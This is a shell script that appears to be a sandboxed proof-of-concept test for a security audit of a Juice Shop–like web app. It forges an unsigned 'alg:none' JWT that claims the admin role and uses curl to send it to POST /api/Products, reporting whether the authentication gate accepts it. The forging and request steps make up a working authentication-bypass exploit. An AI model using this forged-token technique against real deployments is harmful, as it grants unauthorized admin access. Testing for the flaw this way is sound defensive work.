#!/bin/sh
# G26 / A08 (+A01/A07): JWT verified by jws.verify (jws 0.2.6) with NO algorithm allowlist.
# jsonwebtoken 0.4.0 verify (node_modules/jsonwebtoken/index.js:39) and lib/insecurity.ts
# verify/updateAuthenticatedUsers call jws.verify(token, publicKey). jws derives the algorithm
# from the ATTACKER-CONTROLLED token header (node_modules/jws/index.js:58-75,95-100) and jwa
# (node_modules/jwa/index.js:66-76,91) supports "none": alg:"none" => verify(input,sig)=> sig===''.
# So a token with header {"alg":"none"} and an empty signature verifies as valid with no key.
#
# Target: POST /api/Products — the ONLY auth gate in the app (express-jwt isAuthorized,
# server.ts:29, lib/insecurity.ts:26), which ACCESS.md E004 says is admin-only (deny guest).
# A forged alg:none token with role=admin passes the gate and creates a product.
#
# exit 0 = baseline (no token) rejected 401 AND forged alg:none token accepted (2xx create)
# exit 3 = forged token rejected (defense held / algorithm pinned)
# exit 2 = preparation failure
# other  = broken
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"
command -v curl >/dev/null 2>&1 || { echo "prep: curl missing"; exit 2; }

b64url() { base64 | tr '+/' '-_' | tr -d '=\n'; }

header='{"typ":"JWT","alg":"none"}'
payload='{"data":{"id":9999,"email":"forged-admin@sandbox.test","role":"admin"},"iat":1700000000}'
h=$(printf '%s' "$header"  | b64url) || { echo "prep: encode header failed";  exit 2; }
p=$(printf '%s' "$payload" | b64url) || { echo "prep: encode payload failed"; exit 2; }
token="${h}.${p}."   # empty third segment = empty signature

body='{"name":"forged-by-none-alg","description":"created without any valid credential","price":1}'

# Baseline: no Authorization header must be rejected by the gate (ACCESS.md E004 = deny guest).
base=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$BASE/api/Products" \
  -H 'Content-Type: application/json' --data "$body") \
  || { echo "prep: baseline curl failed"; exit 2; }
echo "REQUEST  [baseline] POST $BASE/api/Products   (no Authorization header)"
echo "RESPONSE [baseline] HTTP $base"

# Attack: forged alg:none admin token, no signature, no key, no login.
echo "REQUEST  [forged]   POST $BASE/api/Products   Authorization: Bearer ${token}"
echo "   forged JWT header : $header"
echo "   forged JWT payload: $payload"
atk_body=$(curl -s -o /tmp/g26.out -w '%{http_code}' -X POST "$BASE/api/Products" \
  -H "Authorization: Bearer ${token}" \
  -H 'Content-Type: application/json' --data "$body") \
  || { echo "prep: attack curl failed"; exit 2; }
echo "RESPONSE [forged]   HTTP $atk_body"
echo "RESPONSE [forged]   body: $(cat /tmp/g26.out 2>/dev/null)"

if [ "$base" = "401" ] && { [ "$atk_body" = "200" ] || [ "$atk_body" = "201" ]; }; then
  echo "VULNERABLE: unauthenticated request is 401, but a forged alg:none JWT (no key, no signature) passes the only auth gate and creates a product — jws.verify has no algorithm allowlist (lib/insecurity.ts:28, node_modules/jsonwebtoken/index.js:39)."
  exit 0
fi

if [ "$atk_body" = "401" ]; then
  echo "defense held: forged alg:none token rejected"
  exit 3
fi
echo "unexpected: baseline=$base forged=$atk_body"
exit 1
